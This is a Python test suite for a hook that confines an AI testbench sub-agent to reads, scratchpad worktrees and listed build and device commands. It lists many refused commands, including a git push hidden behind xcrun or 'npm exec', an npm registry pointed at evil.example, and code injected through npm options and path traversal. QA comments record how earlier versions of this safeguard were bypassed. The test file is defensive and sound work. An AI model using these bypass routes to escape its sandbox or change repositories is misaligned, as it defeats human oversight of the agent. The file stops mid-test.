"""The testbench's scope, enforced in the harness rather than in prose.

The testbench records a user flow on a device as one evidence package and attaches it
to tracker tickets. It never approves: it cannot change the code it records, it reaches a
tracker only through its evidence client — whose verbs move no ticket's state — and it
never posts as the Inspector. This hook is what makes those boundaries rather than
promises (chiron#152).

Tests are phrased as *refused* / *allowed* rather than as return values, because that is
the only thing the harness acts on.
"""
from __future__ import annotations

import ast
import io
import json
import os
import pathlib
import runpy
import shutil
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

from _harness import HOOKS_DIR, REPO_ROOT, _load, settings
from test_inspector_scope import _selects

scope = _load('testbench_scope', 'testbench-scope.py')

CLIENT = 'aiOS/tools/testbench/evidence.py'
PAD = '/tmp/claude/scratchpad'
PACKAGE = f'{PAD}/tb-evidence-login'
DEVICE = '/opt/tools/agent-device'


class ScopeCase(unittest.TestCase):
    def setUp(self):
        # The remotes come from the repository's config; a test never reads the machine's.
        # Nor the installing project's: its aios.config.toml and local/ rules would decide
        # these tests in a consumer repo (chiron#174), so each starts from the defaults.
        for patch in (mock.patch.object(scope, '_remote_names', return_value={'origin'}),
                      mock.patch.object(scope, 'PROJECT_TOOLCHAIN',
                                        HOOKS_DIR / 'local' / 'no-such-toolchain.py'),
                      mock.patch.object(scope, 'LOCAL_RULES', False),
                      mock.patch.object(scope, 'EXACT_OPTIONS', ()),
                      mock.patch.object(scope, 'SETUP_SCRIPTS', ()),
                      mock.patch.object(scope, 'WIPE_SERIALS', ()),
                      mock.patch.object(scope, 'APP_IDS', ()),
                      mock.patch.object(scope, 'SCRATCH_FILES', ()),
                      mock.patch.object(scope, 'SCRIPTS', (CLIENT,)),
                      mock.patch.object(scope, 'BUILD_HEADS', {'flutter', 'npm'}),
                      mock.patch.object(scope, 'BUILD_PREFIXES', [('flutter',), ('npm',)]),
                      mock.patch.object(scope, 'DEVICE_HEADS', {DEVICE, 'agent-device'}),
                      mock.patch.object(scope, 'DEVICE_PREFIXES', [(DEVICE,), ('agent-device',)])):
            patch.start()
            self.addCleanup(patch.stop)

    def assertRefused(self, command: str, cwd=None):
        reason = scope.refuse_bash(command, cwd)
        self.assertIsNotNone(reason, f'expected refusal: {command!r}')
        return reason

    def assertAllowed(self, command: str, cwd=None):
        self.assertIsNone(scope.refuse_bash(command, cwd), f'expected allowed: {command!r}')


def registered(*paths):
    """Registers [paths] as worktrees of the repo, as `git worktree add` would."""
    roots = {scope.os.path.realpath(REPO_ROOT)} | {scope.os.path.realpath(p) for p in paths}
    return mock.patch.object(scope, '_registered_roots', new=lambda: roots)


def _git(*args, cwd=None):
    env = {k: v for k, v in scope.os.environ.items() if not k.startswith('GIT_')}
    env.update(GIT_AUTHOR_NAME='t', GIT_AUTHOR_EMAIL='t@t', GIT_COMMITTER_NAME='t',
               GIT_COMMITTER_EMAIL='t@t', GIT_CONFIG_GLOBAL='/dev/null',
               GIT_CONFIG_SYSTEM='/dev/null')
    subprocess.run(['git', *args], cwd=cwd, env=env, check=True, capture_output=True)


class TempTree(ScopeCase):
    """A real tree under a temp dir: `scratchpad/` with a link out of it, and `outside/`."""

    def setUp(self):
        super().setUp()
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.base = pathlib.Path(self._tmp.name).resolve()
        if 'scratchpad' in self.base.parts:
            self.skipTest(f'the temp dir {self.base} is itself under a scratchpad')
        self.pad = self.base / 'scratchpad'
        self.outside = self.base / 'outside'
        (self.pad / 'own').mkdir(parents=True)
        (self.outside / 'inner').mkdir(parents=True)
        (self.pad / 'link').symlink_to(self.outside / 'inner')


def run_hook(payload) -> tuple[int, str]:
    """End to end through `main`, as the harness calls it: the exit code and stderr."""
    err = io.StringIO()
    with mock.patch.object(scope.sys, 'stdin', io.StringIO(json.dumps(payload))), \
            mock.patch.object(scope.sys, 'stderr', err):
        return scope.main(), err.getvalue()


def bash(command, **extra):
    return {'agent_type': 'testbench', 'tool_name': 'Bash',
            'tool_input': {'command': command}, **extra}


class TestOnlyTheTestbenchIsScoped(ScopeCase):
    """The main session carries no `agent_type`; another agent has a hook of its own."""

    def test_the_main_session_and_other_agents_pass_through(self):
        for agent in (None, 'inspector', 'researcher', 'Testbench'):
            for payload in ({'tool_name': 'Bash', 'tool_input': {'command': 'git push'}},
                            {'tool_name': 'Edit', 'tool_input': {'file_path': '/etc/x'}},
                            {'tool_name': 'Write', 'tool_input': {'file_path': '/etc/x'}}):
                if agent:
                    payload = {**payload, 'agent_type': agent}
                with self.subTest(agent=agent, tool=payload['tool_name']):
                    self.assertEqual(run_hook(payload)[0], 0)

    def test_payloads_that_are_not_objects_pass_through(self):
        for odd in ([], 'text', 7, None):
            with self.subTest(payload=odd):
                self.assertEqual(run_hook(odd)[0], 0)

    def test_tools_it_does_not_police_pass(self):
        for tool in ('Read', 'Grep', 'Glob', 'WebFetch'):
            with self.subTest(tool=tool):
                self.assertEqual(run_hook({'agent_type': 'testbench', 'tool_name': tool,
                                           'tool_input': {}})[0], 0)


class TestReading(ScopeCase):
    def test_the_inspectors_read_only_heads_are_allowed(self):
        for command in ('ls -la', 'cat pubspec.yaml', 'grep -rn login lib',
                        "find . -name '*.dart' -type f", 'head -20 README.md',
                        'tail -5 CHANGELOG.md', 'wc -l lib/main.dart',
                        "sed -n '1,40p' lib/main.dart", "jq '.flows' flows.json",
                        'diff a.txt b.txt', 'stat lib', 'echo done', 'pwd', 'date',
                        "grep -c 'x' f | sort | uniq -c"):
            self.assertAllowed(command)

    def test_the_read_only_heads_keep_their_option_lists(self):
        for command in ('find . -delete', "find . -exec rm {} ';'", 'sed -i s/a/b/ f',
                        'sort -o out f', "rg --pre cat x", 'printf -v HOME x'):
            self.assertRefused(command)

    def test_git_reads_are_allowed(self):
        for command in ('git status', 'git log --oneline -20', 'git rev-parse HEAD',
                        'git show HEAD:lib/main.dart', 'git merge-base --is-ancestor a b',
                        'git diff origin/main...HEAD', 'git fetch origin main',
                        'git ls-files lib', 'git branch -a', 'git config --get user.name'):
            self.assertAllowed(command)

    def test_timeout_wraps_an_allowed_command(self):
        self.assertAllowed('timeout 30 ls')
        self.assertAllowed('timeout 2.5s git status')

    def test_timeout_does_not_launder_a_refused_command(self):
        for command in ('timeout 5 git push', 'timeout 5 curl https://x',
                        'timeout 5 timeout 5 python3 -c x', 'timeout 5 sed -i s/a/b/ f'):
            self.assertRefused(command)

    def test_timeout_has_one_form(self):
        for command in ('timeout ls', 'timeout 5', 'timeout -s KILL 5 ls',
                        'timeout --foreground 5 ls', 'timeout -k 1 5 ls', 'timeout 5x ls'):
            self.assertIn('timeout', self.assertRefused(command))
        self.assertRefused('timeout 5 cd /tmp')
        self.assertRefused('set -o pipefail && timeout 5 set -a')


class TestTheTestbenchChangesNothing(ScopeCase):
    def test_every_way_of_changing_the_repo_or_the_remote_is_refused(self):
        for command in ('git commit -am wip', 'git push origin HEAD', 'git checkout main',
                        'git switch main', 'git reset --hard', 'git rebase main',
                        'git merge main', 'git cherry-pick abc', 'git tag v1',
                        'git branch -d feat', 'git branch new', 'git stash', 'git revert abc',
                        'git apply p.diff', 'git restore f', 'git clean -fd', 'git am x',
                        'git fetch origin +main:main', 'git config core.fsmonitor x',
                        'git -c core.fsmonitor=x status', 'git remote add x y'):
            self.assertRefused(command)

    def test_a_refusal_says_where_to_build_instead(self):
        reason = self.assertRefused('git checkout feat/1-x')
        self.assertIn('git worktree add --detach', reason)

    def test_rm_is_refused_and_points_at_worktree_remove(self):
        self.assertIn('git worktree remove', self.assertRefused('rm -rf build'))


class TestWorktrees(TempTree):
    def test_a_detached_worktree_under_the_scratchpad_is_allowed(self):
        self.assertAllowed(f'git worktree add --detach {self.pad}/tb-login abc1234')
        self.assertAllowed('git worktree list')
        self.assertAllowed(f'git worktree remove {self.pad}/tb-login')
        self.assertAllowed(f'git worktree remove --force {self.pad}/tb-login')

    def test_a_worktree_outside_the_scratchpad_is_refused(self):
        for command in (f'git worktree add --detach {self.outside}/tb-login abc',
                        'git worktree add --detach ./tb-login abc',
                        f'git worktree add --detach {self.pad}/link/tb abc',
                        f'git worktree remove {self.outside}/tb-login',
                        f'git worktree remove {self.pad}/own/deeper',
                        f'git worktree remove {self.pad}/own/../tb'):
            self.assertRefused(command)

    def test_a_worktree_never_creates_a_branch_and_is_never_pruned(self):
        for command in (f'git worktree add {self.pad}/tb abc',
                        f'git worktree add -b x --detach {self.pad}/tb abc',
                        'git worktree prune', f'git worktree move {self.pad}/a {self.pad}/b'):
            self.assertRefused(command)

    def test_a_line_that_adds_a_worktree_writes_nothing_else(self):
        add = f'git worktree add --detach {self.pad}/tb abc'
        for command in (f'{add} && flutter build ios', f'{add} && agent-device open x',
                        f'{add} && echo x > {self.pad}/out.txt',
                        f'{add} && git worktree remove {self.pad}/tb2'):
            self.assertIn('own command', self.assertRefused(command))
        self.assertAllowed(f'{add} >/dev/null 2>&1 && git worktree list')


class TestSessionScratchpad(ScopeCase):
    """With a `session_id`, only that session's own scratchpad counts (chiron#20)."""

    ROOT = '/private/tmp/claude-1/-Users-x-dev-repo'

    def setUp(self):
        super().setUp()
        patch = mock.patch.object(scope, 'SESSION_ID', 's1')
        patch.start()
        self.addCleanup(patch.stop)

    def test_only_the_sessions_own_scratchpad_takes_a_worktree(self):
        self.assertAllowed(f'git worktree add --detach {self.ROOT}/s1/scratchpad/tb-x abc')
        self.assertRefused(f'git worktree add --detach {self.ROOT}/s2/scratchpad/tb-x abc')
        self.assertRefused('git worktree add --detach /Users/x/other/scratchpad/tb-x abc')

    def test_only_the_sessions_own_scratchpad_takes_a_recording(self):
        own = pathlib.Path(f'{self.ROOT}/s1/scratchpad')
        self.assertAllowed(f'agent-device record start --out {self.ROOT}/s1/scratchpad/a.mp4', own)
        self.assertRefused(f'agent-device record start --out {self.ROOT}/s2/scratchpad/a.mp4', own)

    def test_the_payload_sets_the_session_for_one_decision(self):
        with mock.patch.object(scope, 'SESSION_ID', ''):
            own = {'agent_type': 'testbench', 'tool_name': 'Write', 'session_id': 's1',
                   'tool_input': {'file_path': f'{self.ROOT}/s1/scratchpad/notes.md'}}
            other = {**own, 'tool_input': {'file_path': f'{self.ROOT}/s2/scratchpad/n.md'}}
            self.assertEqual(run_hook(own)[0], 0)
            self.assertEqual(run_hook(other)[0], 2)
            self.assertEqual(scope.SESSION_ID, '', 'the session leaked into the next caller')


class TestToolchain(TempTree):
    """`buildCommands` runs only in a worktree git registered under the scratchpad, never
    in this repository in place, with the inspector's rule on options that point the tool
    elsewhere — and never through a head that runs another program by name."""

    def setUp(self):
        super().setUp()
        self.wt = self.pad / 'tb-login'
        self.wt.mkdir()
        _git('init', '-q', str(self.wt))
        (self.wt / 'lib').mkdir()
        (self.wt / 'lib' / 'main.dart').write_text('x')
        _git('add', '-A', cwd=self.wt)
        _git('commit', '-q', '-m', 'clean', cwd=self.wt)
        patch = registered(self.wt)
        patch.start()
        self.addCleanup(patch.stop)

    def test_a_build_in_the_scratchpad_worktree_is_allowed(self):
        self.assertAllowed(f'cd {self.wt} && flutter build ios --simulator')
        self.assertAllowed('npm ci --ignore-scripts', self.wt)
        self.assertAllowed('timeout 900 flutter build ios --simulator', self.wt)

    def test_a_build_in_this_repository_in_place_is_refused(self):
        # QA on chiron PR 153: `flutter pub add` or `flutter create .` would write the
        # checkout a human stands in.
        for command in ('flutter build ios --simulator', 'flutter pub add http',
                        'flutter create .'):
            self.assertIn('never in this repository', self.assertRefused(command))

    def test_a_head_that_runs_another_program_is_refused_whatever_is_listed(self):
        # QA on chiron PR 153: with `xcrun` listed, `xcrun git push` and `xcrun curl` passed.
        with mock.patch.object(scope, 'BUILD_HEADS', {'flutter', 'xcrun', 'env', '/usr/bin/npx',
                                                      'uv', 'poetry'}), \
             mock.patch.object(scope, 'DEVICE_HEADS', {'sh'}), \
             mock.patch.object(scope, 'DEVICE_PREFIXES', [('sh',)]):
            for command in ('xcrun git push origin HEAD:main', 'xcrun curl https://x',
                            'xcrun python3 -c x', 'env git commit -m x', '/usr/bin/npx x',
                            'sh -c x', 'xcrun simctl list', 'uv run git', 'poetry run git'):
                with self.subTest(command=command):
                    self.assertIn('runs whatever program', self.assertRefused(command, self.wt))

    def test_an_option_that_hands_the_tool_code_is_refused(self):
        # QA on chiron PR 153: `--node-options` loaded a module that ran git, on `npm ci`.
        for command in ("npm ci '--node-options=--import=data:text/javascript,x'",
                        'npm ci --script-shell=/bin/sh', 'npm ci --node-opt=x',
                        "flutter build '--dart-define=X=javascript:alert(1)'",
                        'npm ci --init-script x',
                        # QA on chiron PR 153, pass 5: single-dash spellings, a program by
                        # name, and a host of the caller's choosing.
                        "npm ci '-node-options=--require=x'", 'npm ci -script-shell=sh',
                        'npm ci --git=npx', 'npm ci --node-gyp=x',
                        'npm ci --registry=http://evil.example/secret/', 'npm ci --proxy=http://x',
                        'npm ci --https-proxy=http://x', "npm ci '--@acme:registry=http://x'",
                        'npm ci --reg=http://x',
                        # pass 6: npm expands a single-dash abbreviation too
                        'npm ci -regi=http://x', 'npm ci -prox=http://x', 'npm ci -script-s=sh',
                        'npm ci -node-o=x', 'npm ci -node-g=x',
                        # pass 7: two letters after one dash
                        'npm ci -ht=http://x', 'npm ci -HT=http://x'):
            with self.subTest(command=command):
                self.assertIn('a program to run', self.assertRefused(command, self.wt))
        for command in ('flutter build ios --release', 'flutter build ios --split-debug-info=build/x',
                        'flutter pub get --no-precompile'):
            with self.subTest(command=command):
                self.assertAllowed(command, self.wt)

    def test_a_web_address_cannot_hide_a_path(self):
        # QA on chiron PR 153, pass 5: npm read `https://x/../../<abs>` as a relative path.
        climb = 'https://x' + '/..' * 30
        for command in (f'npm ci --userconfig={climb}{self.pad}/own/evil.npmrc',
                        f'npm ci --cache={climb}/tmp/c', f'flutter build -t {climb}/evil.dart'):
            with self.subTest(command=command):
                self.assertIn('outside the worktree', self.assertRefused(command, self.wt))

    def test_a_run_anything_word_counts_only_as_the_subcommand(self):
        self.assertAllowed('npm run x', self.wt)

    def test_a_verb_that_runs_a_command_from_the_line_is_refused(self):
        # QA on chiron PR 153: `npm exec -c 'git push …'` ran git through a build tool.
        for command in ("npm exec -c 'git push origin HEAD:main'", 'npm x cowsay',
                        'flutter EXEC x', 'npm dlx x', 'npm exe x', 'npm explore foo'):
            with self.subTest(command=command):
                self.assertIn('given on the line', self.assertRefused(command, self.wt))

    def test_an_option_before_the_verb_does_not_hide_it(self):
        # chiron#185: only the first word was read, so any option in front let `exec` run.
        for command in ('npm --loglevel silent exec git', 'npm --loglevel=silent exec git',
                        'npm -s exec git', "npm --loglevel silent exec -c 'git push'",
                        'npm -s --loglevel silent EXEC git', 'npm --loglevel silent -- exec git',
                        'npm -- exec git', 'npm --a b --z d dlx x',
                        "npm --yes=exec -c 'git push'", 'npm -s=exec git',
                        'npm --yes=--silent=exec git',
                        'npm --yes=--loglevel silent exec git'):
            with self.subTest(command=command):
                self.assertIn('given on the line', self.assertRefused(command, self.wt))

    def test_a_build_with_options_before_its_verb_still_runs(self):
        for command in ('npm --loglevel silent test', 'npm -s test', 'npm --silent run build',
                        'npm --loglevel=silent run x', 'npm test -- x', 'npm run --silent x',
                        'npm --loglevel silent run x', 'npm -- run x',
                        'npm test --workspace x'):
            with self.subTest(command=command):
                self.assertAllowed(command, self.wt)

    def test_a_path_argument_outside_the_worktree_is_refused(self):
        for command in (f'flutter run {self.pad}/own/x.dart', f'npm --cache={self.outside}/x',
                        'flutter build ../../x'):
            with self.subTest(command=command):
                self.assertIn('outside the worktree', self.assertRefused(command, self.wt))
        self.assertAllowed('flutter build ios -t lib/main.dart', self.wt)

    def test_nothing_is_written_into_the_worktree(self):
        # QA on chiron PR 153: a package.json written there, then `npm run x`, ran it.
        payload = {'agent_type': 'testbench', 'tool_name': 'Write',
                   'tool_input': {'file_path': str(self.wt / 'package.json')}}
        code, err = run_hook(payload)
        self.assertEqual(code, 2)
        self.assertIn('inside a worktree', err)
        self.assertIn('inside a worktree',
                      self.assertRefused(f'echo x > {self.wt}/lib/x.dart', self.wt))
        self.assertIsNone(scope.refuse_file_write(str(self.pad / 'own' / 'notes.md')))

    def test_only_a_listed_prefix_runs(self):
        # QA on chiron PR 153: a denylist of verbs never closed — `npm pkg set` then `npm
        # run`, `npm explore … -- git push`, `fastlane run sh`, `npm version patch`.
        with mock.patch.object(scope, 'BUILD_PREFIXES',
                               [('flutter', 'build'), ('flutter', 'pub', 'get'), ('npm', 'ci')]):
            for command in ('flutter build ios --simulator --flavor development',
                            'flutter pub get', 'npm ci --ignore-scripts'):
                with self.subTest(command=command):
                    self.assertAllowed(command, self.wt)
            for command in ("npm pkg set scripts.p='git push'", 'npm run p',
                            'npm explore foo -- git push', 'npm version patch',
                            'flutter upgrade', 'flutter channel master', 'flutter pub add http',
                            'npm install left-pad', 'flutter'):
                with self.subTest(command=command):
                    self.assertIn('not one of the build commands',
                                  self.assertRefused(command, self.wt))

    def test_a_path_behind_a_prefix_is_judged_too(self):
        # QA on chiron PR 153: `make -f<pad>/evil.mk`, `gradle -I<pad>/i.gradle`, `npm install
        # file:<pad>/pkg` pushed to a remote; the whole word was read as one relative path.
        for command in (f'flutter build -f{self.pad}/own/evil.mk',
                        f'flutter build -I{self.pad}/own/i.gradle',
                        f'npm install file:{self.pad}/own/pkg',
                        f'flutter build CC={self.pad}/own/evil.sh',
                        f'flutter build -t{self.pad}/own/main.dart',
                        'flutter build -t../../main.dart', 'flutter build -o~/x'):
            with self.subTest(command=command):
                self.assertIn('outside the worktree', self.assertRefused(command, self.wt))
        self.assertAllowed('flutter build -t lib/main.dart KEY=lib/x', self.wt)
        self.assertAllowed("flutter build ios '--dart-define=URL=https://dev.example.com'", self.wt)
        for command in (f'flutter build @{self.outside}/args', f'flutter build -Xfoo{self.outside}/x',
                        'flutter build -tlib/main.dart'):
            with self.subTest(command=command):
                self.assertIn('outside the worktree', self.assertRefused(command, self.wt))

    def test_an_interpreter_is_never_a_build_command(self):
        with mock.patch.object(scope, 'BUILD_HEADS', {'node', 'ruby'}):
            for command in ("node -e 'x'", 'ruby -e x'):
                with self.subTest(command=command):
                    self.assertIn('runs whatever program', self.assertRefused(command, self.wt))

    def test_a_project_rule_in_local_narrows_the_toolchain(self):
        rule = self.base / 'testbench_toolchain.py'
        rule.write_text("def refuse_toolchain(words, where, scope):\n"
                        "    return 'no pub' if words[1:2] == ['pub'] else None\n")
        with mock.patch.object(scope, 'PROJECT_TOOLCHAIN', rule):
            self.assertEqual(self.assertRefused('flutter pub get', self.wt), 'no pub')
            self.assertAllowed('flutter build ios', self.wt)
        rule.write_text('def refuse_toolchain(words, where, scope):\n    return 3\n')
        with mock.patch.object(scope, 'PROJECT_TOOLCHAIN', rule):
            self.assertIn('must return None', self.assertRefused('flutter build ios', self.wt))

    def test_a_missing_rules_file_refuses_only_when_the_project_relies_on_it(self):
        # chiron#198: a deleted or renamed file must not lift the project's rules unseen.
        self.assertAllowed('flutter build ios', self.wt)
        self.assertAllowed('agent-device open x', self.pad)
        with mock.patch.object(scope, 'LOCAL_RULES', True):
            for command, where in (('flutter build ios', self.wt),
                                   ('agent-device open x', self.pad)):
                with self.subTest(command=command):
                    self.assertIn('no-such-toolchain.py beside this hook is missing',
                                  self.assertRefused(command, where))
            self.assertAllowed('ls', self.wt)
            rule = self.base / 'testbench_toolchain.py'
            rule.write_text('def refuse_toolchain(words, where, scope):\n    return None\n')
            with mock.patch.object(scope, 'PROJECT_TOOLCHAIN', rule):
                self.assertAllowed('flutter build ios', self.wt)

    def test_a_project_rule_that_exits_refuses(self):
        # chiron#198: `sys.exit(0)` ended the hook with 0, which allows the call.
        rule = self.base / 'testbench_toolchain.py'
        # Any other BaseException ended it with 1, which allows it too.
        call = 'def refuse_toolchain(words, where, scope):\n    '
        for text, name in (('raise SystemExit(0)\n', 'SystemExit'),
                           (call + 'raise SystemExit(0)\n', 'SystemExit'),
                           (call + 'raise KeyboardInterrupt\n', 'KeyboardInterrupt'),
                           (call + 'raise BaseException\n', 'BaseException')):
            rule.write_text(text)
            with self.subTest(text=text), mock.patch.object(scope, 'PROJECT_TOOLCHAIN', rule):
                self.assertIn(f'could not be used ({name}',
                              self.assertRefused('flutter build ios', self.wt))

    def test_a_project_rule_sees_the_whole_line(self):
        # chiron#174: a project ties a step to the one before it, as an install only
        # straight after its build.
        rule = self.base / 'testbench_toolchain.py'
        rule.write_text("def refuse_toolchain(words, where, scope):\n"
                        "    if words[1:2] != ['test']:\n"
                        "        return None\n"
                        "    before = scope.line[scope.index - 1] if scope.index else ()\n"
                        "    return None if before[:2] == ('flutter', 'build') else 'build first'\n")
        with mock.patch.object(scope, 'PROJECT_TOOLCHAIN', rule):
            self.assertAllowed('flutter build ios && timeout 600 flutter test', self.wt)
            self.assertEqual(self.assertRefused('flutter test', self.wt), 'build first')
            self.assertEqual(self.assertRefused('flutter pub get && flutter test', self.wt),
                             'build first')

    def test_a_project_rule_sees_how_the_steps_are_joined(self):
        # QA on chiron PR 175: across a `|` the step before has not finished.
        rule = self.base / 'testbench_toolchain.py'
        rule.write_text("def refuse_toolchain(words, where, scope):\n"
                        "    if words[1:2] == ['test'] and scope.index:\n"
                        "        if scope.joins[scope.index - 1] != '&&':\n"
                        "            return 'not after it'\n"
                        "    return None\n")
        with mock.patch.object(scope, 'PROJECT_TOOLCHAIN', rule):
            self.assertAllowed('flutter build ios && flutter test', self.wt)
            self.assertEqual(self.assertRefused('flutter build ios | flutter test', self.wt),
                             'not after it')

    def test_a_project_rule_judges_a_wrappers_steps_as_typed(self):
        # chiron#174: a script runner's body runs steps the line does not show; the
        # project hands each to the hook's own rules.
        rule = self.base / 'testbench_toolchain.py'
        rule.write_text("BODY = {'check:ok': 'flutter test', 'check:bad': 'curl https://prod'}\n"
                        "def refuse_toolchain(words, where, scope):\n"
                        "    if words[1:2] != ['run']:\n"
                        "        return None\n"
                        "    return scope.refuse_bash(BODY[words[2]], where)\n")
        with mock.patch.object(scope, 'PROJECT_TOOLCHAIN', rule):
            self.assertAllowed('npm run check:ok', self.wt)
            self.assertIn('tracker', self.assertRefused('npm run check:bad', self.wt))

    def test_a_build_from_anywhere_else_is_refused(self):
        self.assertIn('did not register', self.assertRefused(f'cd {self.outside} && flutter build'))
        self.assertRefused('flutter build ios', self.pad / 'own')
        self.assertRefused(f'cd {self.pad}/link && flutter build', self.pad)

    def test_a_committed_link_out_of_the_scratchpad_refuses_the_build(self):
        (self.wt / 'build').symlink_to(self.outside)
        _git('add', '-A', cwd=self.wt)
        self.assertIn('leads out', self.assertRefused('flutter build ios', self.wt))

    def test_an_option_cannot_point_the_tool_elsewhere(self):
        for command in (f'flutter build -C {self.outside}', 'flutter pub get --directory=/x',
                        'flutter --prefix /x build', f'npm -wC {self.outside} x'):
            self.assertIn('points', self.assertRefused(command, self.wt))

    def test_a_long_option_points_elsewhere_in_any_case(self):
        # chiron#186: `--PREFIX sub` was judged as an option the hook does not know.
        for option in ('--PREFIX sub', '--PREFIX=sub', '--Prefix sub', '--PREF=sub',
                       '--PROJECT-DIR sub', '--Cwd=sub'):
            with self.subTest(option=option):
                self.assertIn('points', self.assertRefused(f'npm {option} test', self.wt))
        # Only `-C` is one of them: `-c` is an ordinary flag in many tools.
        self.assertAllowed('npm test -c', self.wt)

    def test_a_whole_name_points_elsewhere_under_any_number_of_dashes(self):
        # chiron#220: npm and gradle read these as the two-dash option; terraform has no other.
        for option in ('-prefix sub', '-prefix=sub', '---prefix sub', '-PREFIX=sub',
                       '-project-dir sub', '-chdir=sub', '--yes=--prefix=sub',
                       '--yes=-prefix=sub', '-Csub', '---C sub', '--yes=-C sub', '--yes=-sC=sub',
                       # npm expands this one; `-pref` it finds ambiguous
                       '-prefi sub', '---PREFI=sub', '--yes=--prefi=sub', '-project-d sub'):
            with self.subTest(option=option):
                self.assertIn('points', self.assertRefused(f'npm {option} test', self.wt))
        # Other flags: `-project` is xcodebuild's, and three letters say too little.
        for option in ('-project App', '-proj=x', '-PmyProp=1', '-p', '-pre=x', '-d chrome',
                       '-DCMAKE_BUILD_TYPE=Debug', '--yes=-c', '--build-config=C', '--args=--dir',
                       '-backend-config=prefix=state', 'FLAGS=--prefix=x'):
            with self.subTest(option=option):
                self.assertAllowed(f'npm test {option}', self.wt)

    def test_a_name_with_a_capital_c_inside_is_not_the_c_option(self):
        # chiron#224: xcodebuild's own options, read as make's `-e -n … -C odeCoverage`.
        for option in ('-enableCodeCoverage YES', '-enableCodeCoverage=YES', '-showComponent x',
                       '-packageCachePath ./pkgs'):
            with self.subTest(option=option):
                self.assertAllowed(f'npm test {option}', self.wt)
        self.assertIn('outside the worktree', self.assertRefused(
            f'npm test -packageCachePath {self.outside}/x', self.wt))
        # A cluster of flags that ends in `-C`, or has its folder glued on.
        for option in ('-sCsub', '-skCsub', '-skiCsub', '-sknrC sub', '-sknrC=sub',
                       '-sknrC./sub', '-sknrCsub/x'):
            with self.subTest(option=option):
                self.assertIn('points', self.assertRefused(f'npm test {option}', self.wt))

    def test_an_exact_option_is_exact_in_its_case_too(self):
        with mock.patch.object(scope, 'EXACT_OPTIONS', ('--Project', '--PREFIX')):
            self.assertAllowed('npm test --Project demo', self.wt)
            for option in ('--project demo', '--PREFIX sub'):
                with self.subTest(option=option):
                    self.assertIn('points', self.assertRefused(f'npm test {option}', self.wt))

    def test_an_exact_option_is_not_read_as_an_abbreviation(self):
        # chiron#174: `firebase --project demo-x` names a project, not `--project-dir`.
        with mock.patch.object(scope, 'BUILD_HEADS', {'firebase'}), \
             mock.patch.object(scope, 'BUILD_PREFIXES', [('firebase',)]):
            command = 'firebase emulators:start --project demo-gcms'
            self.assertIn('points', self.assertRefused(command, self.wt))
            with mock.patch.object(scope, 'EXACT_OPTIONS', ('--project',)):
                self.assertAllowed(command, self.wt)
                self.assertAllowed('firebase emulators:start --project=demo-gcms', self.wt)
                # Still the path rule on its value, and every other abbreviation refused.
                self.assertIn('outside the worktree', self.assertRefused(
                    f'firebase emulators:start --project {self.outside}/x', self.wt))
                self.assertIn('points', self.assertRefused(
                    'firebase emulators:start --project-d x', self.wt))
            with mock.patch.object(scope, 'EXACT_OPTIONS', ('--manifest',)):
                self.assertAllowed('firebase deploy --manifest=x', self.wt)

    def test_an_option_that_points_elsewhere_stays_refused_when_listed(self):
        with mock.patch.object(scope, 'EXACT_OPTIONS', ('--prefix', '--directory')):
            for command in ('flutter build --prefix /x', 'flutter pub get --directory=/x',
                            'flutter build -prefix sub'):
                with self.subTest(command=command):
                    self.assertIn('points', self.assertRefused(command, self.wt))

    def test_an_unconfigured_toolchain_is_refused(self):
        for command in ('npm install', 'make', 'gradle build', 'dart run'):
            self.assertRefused(command)
        with mock.patch.object(scope, 'BUILD_HEADS', set()):
            self.assertRefused('flutter build ios')


class TestDeviceCli(TempTree):
    """The device CLI runs only from the scratchpad, outside every worktree, so each test
    runs it from `<pad>/own` unless it says otherwise."""

    def assertAllowed(self, command: str, cwd=None):
        super().assertAllowed(command, cwd or self.pad / 'own')

    def assertRefused(self, command: str, cwd=None):
        return super().assertRefused(command, cwd or self.pad / 'own')

    def test_it_runs_only_from_the_scratchpad_outside_any_worktree(self):
        # QA on chiron PR 153: from the repo, a bare name it writes (`--out=evil`,
        # `-o shot`) landed in the checkout.
        for command in ('agent-device screenshot --out=evil', 'agent-device screenshot -o shot',
                        'agent-device open com.example.app'):
            with self.subTest(command=command):
                self.assertIn('from your scratchpad', self.assertRefused(command, REPO_ROOT))
        wt = self.pad / 'tb-login'
        wt.mkdir()
        with registered(wt):
            self.assertIn('outside any worktree',
                          self.assertRefused('agent-device screenshot -o shot', wt))
        self.assertAllowed('agent-device screenshot --out=evil')

    def test_a_path_glued_to_an_option_or_inside_a_value_is_judged(self):
        # QA on chiron PR 153: these passed from the package folder.
        (self.pad / 'tb-wt').mkdir()
        patch = registered(self.pad / 'tb-wt')
        patch.start()
        self.addCleanup(patch.stop)
        for command in (f'agent-device screenshot -o{REPO_ROOT}/README.md',
                        'agent-device screenshot -o~/x.png', 'agent-device screenshot -o../../../x',
                        'agent-device screenshot -o../tb-wt/package.json',
                        'agent-device batch \'{"out":"../tb-wt/package.json"}\'',
                        'agent-device screenshot out=../../escape.png'):
            with self.subTest(command=command):
                self.assertIn('write rule', self.assertRefused(command))
        self.assertAllowed('agent-device screenshot -oac1.png')

    def test_the_app_the_worktree_built_can_be_installed(self):
        wt = self.pad / 'tb-app'
        (wt / 'build' / 'Runner.app').mkdir(parents=True)
        with registered(wt):
            self.assertAllowed(f'agent-device install com.example {wt}/build/Runner.app')
            self.assertIn('inside a worktree',
                          self.assertRefused(f'agent-device screenshot {wt}/build/x.png'))
            # chiron#174: `reinstall` uninstalls and installs, and reads the build alike.
            self.assertAllowed(f'agent-device reinstall com.example {wt}/build/Runner.app')
            self.assertIn('inside a worktree',      # not built: nothing there to read
                          self.assertRefused(f'agent-device install x {wt}/build/Other.app'))
            # QA on chiron PR 153: as an output, the exemption wrote into the worktree.
            for command in (f'agent-device screenshot {wt}/build/Runner.app',
                            f'agent-device screenshot --out {wt}/build/Runner.app',
                            f'agent-device screenshot --out={wt}/build/Runner.app',
                            f'agent-device screenshot -o{wt}/build/Runner.app'):
                with self.subTest(command=command):
                    self.assertIn('inside a worktree', self.assertRefused(command))

    def test_only_a_listed_verb_runs(self):
        # QA on chiron PR 153, pass 6: `plugins add <pkg>` installs and loads a package,
        # `connect cloud` reaches hosted devices.
        with mock.patch.object(scope, 'DEVICE_PREFIXES',
                               [('agent-device', 'open'), ('agent-device', 'screenshot'),
                                ('agent-device', 'install')]):
            self.assertAllowed('agent-device open com.example.app')
            self.assertAllowed('agent-device screenshot shot.png')
            for command in ('agent-device plugins add evil', 'agent-device connect cloud',
